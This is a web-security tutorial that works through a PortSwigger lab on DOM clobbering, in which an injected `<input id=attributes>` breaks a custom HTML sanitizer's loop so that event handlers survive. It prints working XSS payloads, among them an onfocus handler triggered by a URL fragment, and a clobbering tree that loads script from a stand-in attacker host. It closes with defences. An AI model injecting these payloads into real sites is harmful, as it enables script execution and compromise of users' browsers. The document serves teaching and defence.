# Web Security: DOM Clobbering & HTML Sanitizer Bypasses

- **Category:** Web Application Security & Client-Side Exploitation
- **Skill Level:** Intermediate to Advanced
- **Primary Concepts:** Browser Named Property Resolution, DOM Clobbering Architecture, Clobbering Native Object Properties (`attributes`, `children`), HTML Sanitizer Loop Disruption, Automated Focus Triggering via URL Fragments (`#x`)
- **Case Study:** PortSwigger Web Security Academy — Clobbering DOM Attributes to Bypass HTML Filters

---

## 1. Theoretical Foundations

### 1.1 Named Property Resolution in Browsers
For historical compatibility, web browsers automatically create global references on the `window` and `document` objects for HTML elements that have `id` or `name` attributes:
```html
<form id="userData"></form>
```
In JavaScript:
```javascript
window.userData === document.getElementById('userData'); // true
```

### 1.2 The DOM Clobbering Mechanism
**DOM Clobbering** is an exploitation technique where an attacker injects non-script HTML elements (which pass basic sanitizers) whose `id` or `name` attributes overwrite existing JavaScript variables, configuration objects, or built-in DOM node properties.

#### Clobbering Built-in Element Properties (`x.attributes`)
In the standard DOM specification, every HTML element possesses a native `.attributes` property returning a `NamedNodeMap` of its attributes:
```javascript
var elem = document.getElementById('x');
console.log(elem.attributes); // NamedNodeMap [ id="x", ... ]
```
However, form elements (`<form>`) index their child input elements by `id` or `name` directly on the form object!
If an attacker injects:
```html
<form id="x">
  <input id="attributes">
</form>
```
Now evaluate `x.attributes`:
```javascript
x.attributes === document.getElementById('attributes'); // TRUE!
// The native NamedNodeMap is CLOBBERED by the <input> DOM element!
```

---

## 2. Case Study: Bypassing HTML Sanitizers via DOM Clobbering

### The Vulnerable Sanitizer Architecture
The target application implemented a custom HTML sanitizer designed to strip all event handlers (e.g., `onerror`, `onload`, `onfocus`) before inserting user-submitted comments into the page.

The sanitizer operated using an attribute inspection loop:
```javascript
function sanitize(element) {
    // If element.attributes is clobbered, this loop breaks!
    for (var i = 0; i < element.attributes.length; i++) {
        var attr = element.attributes[i];
        if (attr.name.startsWith('on')) {
            element.removeAttribute(attr.name);
        }
    }
}
```

### The Flaw in the Sanitizer
1. The developer assumed `element.attributes` would always return a native `NamedNodeMap` with a numeric `.length` property.
2. By injecting `<form id=x><input id=attributes></form>`, `element.attributes` resolves to the `<input>` element instead of the attribute map.
3. An `<input>` DOM node does not have an integer `.length` property (`input.length === undefined`).
4. The condition `i < element.attributes.length` evaluates to `0 < undefined` $\rightarrow$ **`false`**!
5. **Result:** The sanitization loop aborts on the very first iteration without inspecting or removing a single attribute, allowing arbitrary event handlers on the `<form>` to persist intact!

### Exploit Payload Crafting
To achieve zero-click code execution without requiring user interaction:
```html
<form id=x tabindex=1 onfocus=print()>
  <input id=attributes>
</form>
```
- `id=x`: Gives the form an anchorable identity.
- `tabindex=1`: Makes the form focusable.
- `onfocus=print()`: The executable payload (survives because `attributes` is clobbered).
- `<input id=attributes>`: Performs the clobbering of `form.attributes`.

### Automated Execution via URL Fragment (`#x`)
When a browser navigates to a URL containing a fragment hash matching an element's `id`:
```text
https://target-lab.net/post?commentId=123#x
```
The browser automatically scrolls to and sets focus on element `x`. As focus is received, the `onfocus` event handler triggers instantly, executing `print()` or arbitrary JavaScript.

---

## 3. Systematic Methodology for Auditing DOM Clobbering

```
[ Target Web Application ]
            │
            ▼
[ Step 1: Audit Global Variable Lookups ]
  • Inspect JavaScript code for:
    `let config = window.config || defaultSettings;`
    `let apiEndpoint = window.API_URL || '/api';`
            │
            ▼
[ Step 2: Audit Sanitizer & DOM Inspection Logic ]
  • Check if sanitizers iterate `element.attributes` or `element.children`.
  • Check if code expects an Object but can resolve to a HTMLCollection.
            │
            ▼
[ Step 3: Craft Clobbering Trees ]
  • Single Property Clobber: `<a id="config" href="javascript:alert(1)">`
  • Two-Level Property Clobber:
    `<form id="config"><input id="url" value="https://attacker.com/malicious.js"></form>`
    (Resolves `window.config.url.value`)
  • Attribute Map Clobber:
    `<form id="x"><input id="attributes"></form>`
            │
            ▼
[ Step 4: Pair with Automatic Trigger ]
  • Use autofocus or `#id` URL fragments to execute without user clicks.
```

---

## 4. Defensive & Real-World Remediation

### 4.1 Harden Property Lookups
Never access sensitive object properties directly on global `window` or DOM elements without type validation:
```javascript
// VULNERABLE: Can be clobbered by <a id="config">
var apiUrl = window.config && window.config.url;

// SECURE: Strict type and ownership validation
var apiUrl = (typeof window.config === 'object' && !(window.config instanceof Element)) 
             ? window.config.url 
             : '/default/api';
```

### 4.2 Safe Attribute Retrieval
When building custom filters or inspecting DOM attributes, never rely on direct property access (`element.attributes`). Use prototype methods:
```javascript
// SECURE: Calls the native NamedNodeMap getter from Element prototype
var attrs = Function.prototype.call.bind(
    Object.getOwnPropertyDescriptor(Element.prototype, 'attributes').get
)(element);
```

### 4.3 Use Production Sanitizers (DOMPurify)
Always use battle-tested, actively maintained libraries such as **DOMPurify** with DOM clobbering protection enabled by default (`SANITIZE_DOM: true`). DOMPurify automatically strips malicious `id` and `name` collisions before inserting markup into the document.
